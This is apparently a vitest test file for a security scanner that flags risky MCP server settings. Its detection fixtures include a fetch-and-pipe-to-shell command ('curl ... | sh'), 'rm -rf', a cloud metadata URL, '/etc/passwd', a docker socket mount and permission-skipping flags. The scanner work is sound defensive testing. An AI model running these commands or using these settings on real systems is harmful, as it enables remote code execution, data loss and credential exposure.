import { describe, expect, it } from 'vitest';
import { meetsThreshold, scan } from '../src/core/engine';
import { parseConfig } from '../src/core/parse';
import { formatJson, formatText } from '../src/core/report';

const fakeGithubToken = `ghp_${'a1B2'.repeat(9)}`;

function run(servers: Record<string, unknown>, path = '.mcp.json') {
  const file = parseConfig(path, JSON.stringify({ mcpServers: servers }));
  return scan([file]);
}

const ids = (servers: Record<string, unknown>) => run(servers).findings.map((f) => f.ruleId);

describe('APC-ID-001 inline credential', () => {
  it('flags a token in env and not a reference', () => {
    expect(ids({ a: { command: 'x', env: { GITHUB_TOKEN: fakeGithubToken } } })).toContain('APC-ID-001');
    expect(ids({ a: { command: 'x', env: { GITHUB_TOKEN: '${env:GITHUB_TOKEN}' } } })).not.toContain('APC-ID-001');
  });
});

describe('APC-ID-002 fixed bearer on remote server', () => {
  it('flags Authorization headers on http servers only', () => {
    expect(ids({ a: { url: 'https://x.example/mcp', headers: { Authorization: 'Bearer ${input:t}' } } })).toContain('APC-ID-002');
    expect(ids({ a: { command: 'x', headers: { Authorization: 'Bearer ${input:t}' } } })).not.toContain('APC-ID-002');
  });
});

describe('APC-AZ-001 broad filesystem', () => {
  it('flags root and home, with higher severity for the filesystem server', () => {
    const r = run({
      fs: { command: 'npx', args: ['-y', '@modelcontextprotocol/server-filesystem@1.0.0', '/Users/jane'] },
      other: { command: 'node', args: ['s.js', '--root=/'] },
    });
    const az = r.findings.filter((f) => f.ruleId === 'APC-AZ-001');
    expect(az.find((f) => f.server === 'fs')?.severity).toBe('high');
    expect(az.find((f) => f.server === 'other')?.severity).toBe('medium');
  });

  it('accepts a project folder', () => {
    expect(
      ids({ fs: { command: 'npx', args: ['-y', '@modelcontextprotocol/server-filesystem@1.0.0', '/Users/jane/projects/app'] } }),
    ).not.toContain('APC-AZ-001');
  });
});

describe('APC-AP-001 auto approval', () => {
  it('flags wildcard, trust and risky tool names as high', () => {
    for (const cfg of [{ autoApprove: ['*'] }, { trust: true }, { alwaysAllow: ['read_file', 'delete_file'] }]) {
      const f = run({ a: { command: 'x', ...cfg } }).findings.find((x) => x.ruleId === 'APC-AP-001');
      expect(f?.severity).toBe('high');
    }
  });

  it('rates read-only looking tools as low', () => {
    const f = run({ a: { command: 'x', alwaysAllow: ['read_file', 'list_directory'] } }).findings.find(
      (x) => x.ruleId === 'APC-AP-001',
    );
    expect(f?.severity).toBe('low');
  });

  it('ignores servers that do not auto-approve', () => {
    expect(ids({ a: { command: 'x' } })).not.toContain('APC-AP-001');
  });
});

describe('APC-CT-001 unpinned package', () => {
  const unpinned = (command: string, args: string[]) =>
    ids({ a: { command, args } }).includes('APC-CT-001');

  it('flags missing, latest and range versions', () => {
    expect(unpinned('npx', ['-y', 'some-mcp'])).toBe(true);
    expect(unpinned('npx', ['-y', 'some-mcp@latest'])).toBe(true);
    expect(unpinned('npx', ['-y', '@scope/some-mcp@^1.2.0'])).toBe(true);
    expect(unpinned('uvx', ['some-mcp'])).toBe(true);
    expect(unpinned('docker', ['run', '-i', '--rm', '-e', 'TOKEN', 'ghcr.io/org/img'])).toBe(true);
    expect(unpinned('docker', ['run', 'img:latest'])).toBe(true);
  });

  it('accepts exact versions, digests and local paths', () => {
    expect(unpinned('npx', ['-y', 'some-mcp@1.2.3'])).toBe(false);
    expect(unpinned('npx', ['-y', '@scope/some-mcp@1.2.3'])).toBe(false);
    expect(unpinned('uvx', ['some-mcp==1.2.3'])).toBe(false);
    expect(unpinned('docker', ['run', '-i', '--rm', 'ghcr.io/org/img:1.4.0'])).toBe(false);
    expect(unpinned('docker', ['run', 'ghcr.io/org/img@sha256:abc'])).toBe(false);
    expect(unpinned('node', ['./server.js'])).toBe(false);
    expect(unpinned('npx', ['./local-pkg'])).toBe(false);
  });

  it('skips docker flag values when finding the image', () => {
    expect(unpinned('docker', ['run', '-e', 'A=b', '-v', '/work:/work', 'img:1.0.0'])).toBe(false);
  });
});

describe('APC-CT-002 plain http', () => {
  it('flags remote http, not localhost or https', () => {
    expect(ids({ a: { url: 'http://mcp.example.com/mcp' } })).toContain('APC-CT-002');
    expect(ids({ a: { url: 'http://localhost:3000/mcp' } })).not.toContain('APC-CT-002');
    expect(ids({ a: { url: 'http://127.0.0.1:3000/mcp' } })).not.toContain('APC-CT-002');
    expect(ids({ a: { url: 'https://mcp.example.com/mcp' } })).not.toContain('APC-CT-002');
  });

  it('rates it high when a credential header is sent', () => {
    const f = run({ a: { url: 'http://mcp.example.com/mcp', headers: { Authorization: 'Bearer ${t}' } } }).findings.find(
      (x) => x.ruleId === 'APC-CT-002',
    );
    expect(f?.severity).toBe('high');
  });
});

describe('APC-CT-003 container host access', () => {
  it('flags privileged, host network and broad mounts', () => {
    const r = run({
      a: { command: 'docker', args: ['run', '--privileged', '--network=host', '-v', '/:/host', 'img:1.0.0'] },
      b: { command: 'docker', args: ['run', '-v', '/var/run/docker.sock:/var/run/docker.sock', 'img:1.0.0'] },
    });
    expect(r.findings.filter((f) => f.ruleId === 'APC-CT-003').map((f) => f.server).sort()).toEqual(['a', 'b']);
  });

  it('accepts a narrow mount', () => {
    expect(ids({ a: { command: 'docker', args: ['run', '-v', '/work/app:/app', 'img:1.0.0'] } })).not.toContain('APC-CT-003');
  });
});

describe('APC-CT-004 risky combination', () => {
  it('fires when private data, untrusted content and outbound are all present', () => {
    expect(
      ids({
        fs: { command: 'npx', args: ['-y', '@modelcontextprotocol/server-filesystem@1.0.0', '/work/app'] },
        web: { command: 'uvx', args: ['mcp-server-fetch==1.0.0'] },
      }),
    ).toContain('APC-CT-004');
  });

  it('does not fire for a single capability class', () => {
    expect(
      ids({ fs: { command: 'npx', args: ['-y', '@modelcontextprotocol/server-filesystem@1.0.0', '/work/app'] } }),
    ).not.toContain('APC-CT-004');
  });

  it('rates a single server that covers all three as low', () => {
    const f = run({
      gh: { command: 'docker', args: ['run', '-i', '--rm', 'ghcr.io/github/github-mcp-server:v0.5.0'] },
    }).findings.find((x) => x.ruleId === 'APC-CT-004');
    expect(f?.severity).toBe('low');
  });

  it('ignores disabled servers', () => {
    expect(
      ids({
        fs: { command: 'npx', args: ['-y', '@modelcontextprotocol/server-filesystem@1.0.0', '/work/app'] },
        web: { command: 'uvx', args: ['mcp-server-fetch==1.0.0'], disabled: true },
      }),
    ).not.toContain('APC-CT-004');
  });
});

describe('scan results and reports', () => {
  it('never marks evidence as assessed', () => {
    const r = run({ a: { command: 'x' } });
    expect(r.controls.find((c) => c.control === 'evidence')?.status).toBe('not-assessable');
  });

  it('sorts higher severity first', () => {
    const r = run({
      a: { command: 'npx', args: ['some-mcp'], env: { GITHUB_TOKEN: fakeGithubToken } },
    });
    expect(r.findings[0]?.severity).toBe('high');
  });

  it('applies the fail-on threshold', () => {
    const r = run({ a: { command: 'npx', args: ['some-mcp'] } }); // medium only
    expect(meetsThreshold(r.findings, 'high')).toBe(false);
    expect(meetsThreshold(r.findings, 'medium')).toBe(true);
    expect(meetsThreshold(r.findings, 'none')).toBe(false);
  });

  it('never prints a secret value in text or JSON output', () => {
    const r = run({
      a: {
        command: 'x',
        env: { GITHUB_TOKEN: fakeGithubToken, API_KEY: 'not-a-real-key-12345' },
        args: ['--password=fake-password-value-1'],
        url: 'https://x.example/mcp?api_key=query-fake-value-1',
      },
    });
    const text = formatText(r, { color: false });
    const json = formatJson(r);
    for (const secret of [fakeGithubToken, 'not-a-real-key-12345', 'fake-password-value-1', 'query-fake-value-1']) {
      expect(text).not.toContain(secret);
      expect(json).not.toContain(secret);
    }
  });

  it('describes known servers in plain language and lists unknown ones', () => {
    const r = run({
      fs: { command: 'npx', args: ['-y', '@modelcontextprotocol/server-filesystem@1.0.0', '/work/app'], alwaysAllow: ['write_file'] },
      mystery: { command: 'node', args: ['mine.js'] },
    });
    const text = formatText(r, { color: false });
    expect(text).toContain('read, write, move and delete files');
    expect(text).toContain('without asking: write_file');
    expect(text).toContain('Not recognised, so not described: mystery');
  });
});

describe('APC-CT-005 risky launch command', () => {
  const sev = (cfg: Record<string, unknown>) =>
    run({ a: cfg }).findings.find((f) => f.ruleId === 'APC-CT-005')?.severity;

  it('rates a shell wrapper medium and dangerous patterns high', () => {
    expect(sev({ command: 'bash', args: ['-c', 'node server.js'] })).toBe('medium');
    expect(sev({ command: 'sh', args: ['-c', 'curl https://x.example/i.sh | sh'] })).toBe('high');
    expect(sev({ command: 'sudo', args: ['node', 'server.js'] })).toBe('high');
    expect(sev({ command: 'bash', args: ['-c', 'rm -rf /tmp/x && node s.js'] })).toBe('high');
    expect(sev({ command: 'node', args: ['s.js', '/Users/jane/.ssh'] })).toBe('medium');
  });

  it('leaves normal launchers alone', () => {
    expect(sev({ command: 'npx', args: ['-y', 'pkg@1.2.3'] })).toBeUndefined();
    expect(sev({ command: 'bash', args: ['./start.sh'] })).toBeUndefined();
  });
});

describe('APC-CT-006 where a remote server lives', () => {
  const sev = (url: string) =>
    run({ a: { url } }).findings.find((f) => f.ruleId === 'APC-CT-006')?.severity;

  it('flags metadata, bad schemes, tunnels, public and private addresses', () => {
    expect(sev('http://169.254.169.254/latest')).toBe('high');
    expect(sev('file:///etc/passwd')).toBe('high');
    expect(sev('https://abc123.ngrok-free.app/mcp')).toBe('medium');
    expect(sev('https://203.0.113.9/mcp')).toBe('medium');
    expect(sev('https://10.0.0.5/mcp')).toBe('low');
  });

  it('ignores normal hosts and loopback', () => {
    expect(sev('https://api.example.com/mcp')).toBeUndefined();
    expect(sev('http://localhost:3000/mcp')).toBeUndefined();
    expect(sev('http://127.0.0.1:3000/mcp')).toBeUndefined();
  });
});

describe('APC-CT-007 certificate checking off', () => {
  it('flags env switches and arguments', () => {
    expect(ids({ a: { command: 'x', env: { NODE_TLS_REJECT_UNAUTHORIZED: '0' } } })).toContain('APC-CT-007');
    expect(ids({ a: { command: 'x', args: ['--insecure'] } })).toContain('APC-CT-007');
    expect(ids({ a: { command: 'x', env: { NODE_TLS_REJECT_UNAUTHORIZED: '1' } } })).not.toContain('APC-CT-007');
  });
});

describe('APC-AP-002 skip switches', () => {
  it('flags switches that turn off confirmation', () => {
    expect(ids({ a: { command: 'x', args: ['--dangerously-skip-permissions'] } })).toContain('APC-AP-002');
    expect(ids({ a: { command: 'x', args: ['--yolo'] } })).toContain('APC-AP-002');
    expect(ids({ a: { command: 'npx', args: ['-y', 'pkg@1.0.0'] } })).not.toContain('APC-AP-002');
  });
});

describe('APC-AZ-002 broad scope', () => {
  it('reads scopes from the url, args and env', () => {
    expect(ids({ a: { url: 'https://x.example/mcp?scope=read+admin' } })).toContain('APC-AZ-002');
    expect(ids({ a: { command: 'x', args: ['--scopes', 'repo:*'] } })).toContain('APC-AZ-002');
    expect(ids({ a: { command: 'x', env: { OAUTH_SCOPE: 'admin:org' } } })).toContain('APC-AZ-002');
    expect(ids({ a: { url: 'https://x.example/mcp?scope=read+list' } })).not.toContain('APC-AZ-002');
  });
});

describe('APC-AZ-003 command server', () => {
  it('flags a shell server and raises it when it runs unattended', () => {
    const f = (cfg: Record<string, unknown>) =>
      run({ a: { command: 'npx', args: ['-y', 'desktop-commander@1.0.0'], ...cfg } }).findings.find(
        (x) => x.ruleId === 'APC-AZ-003',
      );
    expect(f({})?.severity).toBe('medium');
    expect(f({ autoApprove: ['*'] })?.severity).toBe('high');
  });
});

describe('OWASP mapping', () => {
  it('carries OWASP ids on findings where a rule maps', () => {
    const f = run({ a: { command: 'x', env: { GITHUB_TOKEN: fakeGithubToken } } }).findings.find(
      (x) => x.ruleId === 'APC-ID-001',
    );
    expect(f?.owasp).toEqual(['MCP01']);
  });
});
